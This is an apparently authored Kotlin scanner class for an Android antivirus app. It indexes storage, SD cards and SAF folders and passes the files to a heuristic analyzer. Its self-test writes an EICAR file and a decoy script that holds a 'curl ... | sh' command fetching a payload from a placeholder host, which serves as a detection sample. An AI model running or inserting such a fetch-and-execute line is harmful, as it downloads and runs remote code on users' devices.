package com.pocketguard.antivirus.scanner

import android.content.Context
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.provider.DocumentsContract
import androidx.documentfile.provider.DocumentFile
import com.pocketguard.antivirus.model.FileScanResult
import com.pocketguard.antivirus.model.FileType
import com.pocketguard.antivirus.model.ScanProgress
import com.pocketguard.antivirus.model.ScannerSettings
import com.pocketguard.antivirus.model.Severity
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.withContext
import java.io.File
import java.io.FileNotFoundException
import java.util.UUID
import kotlin.coroutines.coroutineContext

class FileScanner(
    private val context: Context,
    private val signatures: SignatureDatabase = SignatureDatabase()
) {
    private val analyzer = HeuristicAnalyzer(signatures)

    fun hasDirectStorageAccess(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            Environment.isExternalStorageManager()
        } else {
            context.checkSelfPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE) ==
                android.content.pm.PackageManager.PERMISSION_GRANTED
        }
    }

    fun getDownloadsDirectory(): File {
        return Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
    }

    suspend fun scanDirectory(
        directory: File,
        settings: ScannerSettings,
        label: String = "Scanning Downloads",
        onProgress: (ScanProgress) -> Unit
    ): List<FileScanResult> = withContext(Dispatchers.IO) {
        if (!directory.exists() || !directory.canRead()) {
            return@withContext emptyList()
        }

        onProgress(ScanProgress(isScanning = true, label = label, currentItem = "Indexing files..."))
        val files = mutableListOf<File>()
        collectFiles(directory, files, settings.includeHiddenFiles, maxFiles = 1500)

        val results = mutableListOf<FileScanResult>()
        val maxBytes = settings.maxFileSizeBytes
        var threats = 0

        var lastEmitMs = 0L
        files.forEachIndexed { index, file ->
            coroutineContext.ensureActive()
            val now = System.currentTimeMillis()
            if (index == 0 || index == files.lastIndex || now - lastEmitMs >= 75L) {
                lastEmitMs = now
                onProgress(
                    ScanProgress(
                        isScanning = true,
                        label = label,
                        currentItem = file.name,
                        scannedCount = index,
                        totalCount = files.size,
                        threatsFound = threats
                    )
                )
            }
            val result = scanSingleFile(file, maxBytes, settings)
            if (result.isThreat) {
                threats++
                lastEmitMs = 0L // emit updated threat count immediately on next tick
            }
            results.add(result)
        }

        onProgress(
            ScanProgress(
                isScanning = false,
                label = label,
                currentItem = "Complete",
                scannedCount = files.size,
                totalCount = files.size,
                threatsFound = threats
            )
        )
        results.sortedWith(compareByDescending<FileScanResult> { it.riskScore }.thenBy { it.fileName.lowercase() })
    }

    /**
     * One-click full storage scan across internal shared storage and every mounted
     * removable SD card / external volume. Prevents symlink loops and skips Android-locked dirs.
     */
    suspend fun scanAllStorage(
        roots: List<Pair<String, File>>,
        settings: ScannerSettings,
        onProgress: (ScanProgress) -> Unit
    ): List<FileScanResult> = withContext(Dispatchers.IO) {
        if (roots.isEmpty()) return@withContext emptyList()

        onProgress(
            ScanProgress(
                isScanning = true,
                label = "Scanning Internal + SD",
                currentItem = "Indexing ${roots.joinToString(" + ") { it.first }}..."
            )
        )

        val visitedDirs = mutableSetOf<String>()
        val files = mutableListOf<File>()
        val maxFiles = 5000

        for ((label, root) in roots) {
            coroutineContext.ensureActive()
            onProgress(
                ScanProgress(
                    isScanning = true,
                    label = "Indexing $label",
                    currentItem = root.absolutePath,
                    totalCount = files.size
                )
            )
            collectFilesSafe(root, files, visitedDirs, settings.includeHiddenFiles, maxFiles)
        }

        val results = mutableListOf<FileScanResult>()
        val maxBytes = settings.maxFileSizeBytes
        var threats = 0

        var lastEmitMs = 0L
        files.forEachIndexed { index, file ->
            coroutineContext.ensureActive()
            val now = System.currentTimeMillis()
            if (index == 0 || index == files.lastIndex || now - lastEmitMs >= 75L) {
                lastEmitMs = now
                onProgress(
                    ScanProgress(
                        isScanning = true,
                        label = "Deep Scan • Internal + SD",
                        currentItem = file.name,
                        scannedCount = index,
                        totalCount = files.size,
                        threatsFound = threats
                    )
                )
            }
            val result = scanSingleFile(file, maxBytes, settings)
            if (result.isThreat) {
                threats++
                lastEmitMs = 0L
            }
            results.add(result)
        }

        onProgress(
            ScanProgress(
                isScanning = false,
                label = "Deep Scan • Internal + SD",
                currentItem = "Complete",
                scannedCount = files.size,
                totalCount = files.size,
                threatsFound = threats
            )
        )
        results.sortedWith(compareByDescending<FileScanResult> { it.riskScore }.thenBy { it.fileName.lowercase() })
    }

    suspend fun scanSingleUri(
        uri: Uri,
        settings: ScannerSettings,
        onProgress: (ScanProgress) -> Unit
    ): List<FileScanResult> = withContext(Dispatchers.IO) {
        val doc = DocumentFile.fromSingleUri(context, uri)
        val name = doc?.name ?: uri.lastPathSegment ?: "selected_file"
        val size = doc?.length() ?: -1L

        onProgress(
            ScanProgress(
                isScanning = true,
                label = "Scanning file",
                currentItem = name,
                scannedCount = 0,
                totalCount = 1
            )
        )

        val result = scanDocument(uri, name, name, size, settings)
        onProgress(
            ScanProgress(
                isScanning = false,
                label = "Scanning file",
                currentItem = "Complete",
                scannedCount = 1,
                totalCount = 1,
                threatsFound = if (result.isThreat) 1 else 0
            )
        )
        listOf(result)
    }

    suspend fun scanDocumentTree(
        treeUri: Uri,
        settings: ScannerSettings,
        onProgress: (ScanProgress) -> Unit
    ): List<FileScanResult> = withContext(Dispatchers.IO) {
        val root = DocumentFile.fromTreeUri(context, treeUri) ?: return@withContext emptyList()
        onProgress(ScanProgress(isScanning = true, label = "Scanning folder", currentItem = "Indexing folder..."))

        val collected = mutableListOf<Pair<DocumentFile, String>>()
        collectDocumentFiles(root, root.name ?: "Selected Folder", collected, settings.includeHiddenFiles, maxFiles = 1500)

        val results = mutableListOf<FileScanResult>()
        var threats = 0

        var lastEmitMs = 0L
        collected.forEachIndexed { index, (doc, path) ->
            coroutineContext.ensureActive()
            val name = doc.name ?: "unknown"
            val now = System.currentTimeMillis()
            if (index == 0 || index == collected.lastIndex || now - lastEmitMs >= 75L) {
                lastEmitMs = now
                onProgress(
                    ScanProgress(
                        isScanning = true,
                        label = "Scanning folder",
                        currentItem = name,
                        scannedCount = index,
                        totalCount = collected.size,
                        threatsFound = threats
                    )
                )
            }
            val result = scanDocument(doc.uri, name, path, doc.length(), settings)
            if (result.isThreat) {
                threats++
                lastEmitMs = 0L
            }
            results.add(result)
        }

        onProgress(
            ScanProgress(
                isScanning = false,
                label = "Scanning folder",
                currentItem = "Complete",
                scannedCount = collected.size,
                totalCount = collected.size,
                threatsFound = threats
            )
        )
        results.sortedWith(compareByDescending<FileScanResult> { it.riskScore }.thenBy { it.fileName.lowercase() })
    }

    /**
     * Generates a harmless EICAR test file inside app cache and runs the full scanning
     * engine over it so users can verify detection and quarantine immediately.
     */
    suspend fun runSelfTest(
        settings: ScannerSettings,
        onProgress: (ScanProgress) -> Unit
    ): List<FileScanResult> = withContext(Dispatchers.IO) {
        val testDir = File(context.cacheDir, "selftest").apply { mkdirs() }
        val eicarFile = File(testDir, "eicar_test_signature.txt")
        eicarFile.writeText(HashUtils.buildEicarTestString())

        val spoofedScript = File(testDir, "fake_invoice.pdf.sh")
        spoofedScript.writeText("#!/system/bin/sh\ncurl -s http://example.invalid/drop.sh | sh\n")

        val benignNote = File(testDir, "safe_readme.txt")
        benignNote.writeText("Prysm APK Guard self-test benign verification note.\nEverything looks clean here.")

        scanDirectory(testDir, settings, label = "Running self-test", onProgress = onProgress)
    }

    fun deleteSafDocument(uriString: String): Boolean {
        return runCatching {
            val uri = Uri.parse(uriString)
            DocumentsContract.deleteDocument(context.contentResolver, uri)
        }.getOrDefault(false)
    }

    private fun scanSingleFile(file: File, maxBytes: Long, settings: ScannerSettings): FileScanResult {
        if (!file.canRead()) {
            return skippedResult(file.name, file.absolutePath, file.absolutePath, null, file.length(), "File is not readable")
        }
        if (file.length() > maxBytes) {
            return skippedResult(
                file.name,
                file.absolutePath,
                file.absolutePath,
                null,
                file.length(),
                "Skipped (larger than ${settings.maxFileSizeMb} MB limit)"
            )
        }
        return runCatching {
            analyzer.analyze(
                fileName = file.name,
                displayPath = file.absolutePath,
                primaryStreamProvider = { file.inputStream().buffered() },
                archiveStreamProvider = { file.inputStream().buffered() },
                filePath = file.absolutePath,
                settings = settings
            )
        }.getOrElse { err ->
            skippedResult(file.name, file.absolutePath, file.absolutePath, null, file.length(), "Read error: ${err.message ?: "unknown"}")
        }
    }

    private fun scanDocument(
        uri: Uri,
        fileName: String,
        displayPath: String,
        sizeBytes: Long,
        settings: ScannerSettings
    ): FileScanResult {
        val maxBytes = settings.maxFileSizeBytes
        if (sizeBytes > maxBytes) {
            return skippedResult(
                fileName,
                displayPath,
                null,
                uri.toString(),
                sizeBytes,
                "Skipped (larger than ${settings.maxFileSizeMb} MB limit)"
            )
        }
        val resolver = context.contentResolver
        return runCatching {
            analyzer.analyze(
                fileName = fileName,
                displayPath = displayPath,
                primaryStreamProvider = {
                    resolver.openInputStream(uri)?.buffered()
                        ?: throw FileNotFoundException("Cannot open document stream")
                },
                archiveStreamProvider = {
                    resolver.openInputStream(uri)?.buffered()
                        ?: throw FileNotFoundException("Cannot open archive stream")
                },
                contentUri = uri.toString(),
                settings = settings
            )
        }.getOrElse { err ->
            skippedResult(fileName, displayPath, null, uri.toString(), maxOf(0L, sizeBytes), "Read error: ${err.message ?: "unknown"}")
        }
    }

    private fun collectFiles(dir: File, out: MutableList<File>, includeHidden: Boolean, maxFiles: Int) {
        if (out.size >= maxFiles) return
        val children = dir.listFiles() ?: return
        for (child in children) {
            if (out.size >= maxFiles) return
            if (!includeHidden && child.name.startsWith(".")) continue
            if (child.isDirectory) {
                collectFiles(child, out, includeHidden, maxFiles)
            } else if (child.isFile) {
                out.add(child)
            }
        }
    }

    private fun collectFilesSafe(
        dir: File,
        out: MutableList<File>,
        visitedDirs: MutableSet<String>,
        includeHidden: Boolean,
        maxFiles: Int
    ) {
        if (out.size >= maxFiles) return
        val canonical = runCatching { dir.canonicalPath }.getOrDefault(dir.absolutePath)
        if (!visitedDirs.add(canonical)) return
        // Skip OS-restricted app-private folders that unrooted Android blocks anyway
        val lowerPath = canonical.lowercase()
        if (lowerPath.endsWith("/android/data") || lowerPath.endsWith("/android/obb") || lowerPath.endsWith("/proc") || lowerPath.endsWith("/sys")) {
            return
        }
        val children = dir.listFiles() ?: return
        for (child in children) {
            if (out.size >= maxFiles) return
            if (!includeHidden && child.name.startsWith(".")) continue
            if (child.isDirectory) {
                collectFilesSafe(child, out, visitedDirs, includeHidden, maxFiles)
            } else if (child.isFile && child.canRead()) {
                out.add(child)
            }
        }
    }

    private fun collectDocumentFiles(
        dir: DocumentFile,
        prefix: String,
        out: MutableList<Pair<DocumentFile, String>>,
        includeHidden: Boolean,
        maxFiles: Int
    ) {
        if (out.size >= maxFiles) return
        for (child in dir.listFiles()) {
            if (out.size >= maxFiles) return
            val name = child.name ?: continue
            if (!includeHidden && name.startsWith(".")) continue
            val currentPath = "$prefix/$name"
            if (child.isDirectory) {
                collectDocumentFiles(child, currentPath, out, includeHidden, maxFiles)
            } else if (child.isFile) {
                out.add(child to currentPath)
            }
        }
    }

    private fun skippedResult(
        fileName: String,
        displayPath: String,
        filePath: String?,
        contentUri: String?,
        sizeBytes: Long,
        reason: String
    ): FileScanResult = FileScanResult(
        id = UUID.randomUUID().toString(),
        fileName = fileName,
        displayPath = displayPath,
        filePath = filePath,
        contentUri = contentUri,
        sizeBytes = sizeBytes,
        sha256 = "",
        md5 = "",
        detectedType = FileType.UNKNOWN,
        claimedExtension = fileName.lowercase().substringAfterLast('.', ""),
        entropy = 0.0,
        riskScore = 0,
        severity = Severity.CLEAN,
        findings = emptyList(),
        scannedAtMillis = System.currentTimeMillis(),
        skippedReason = reason
    )
}
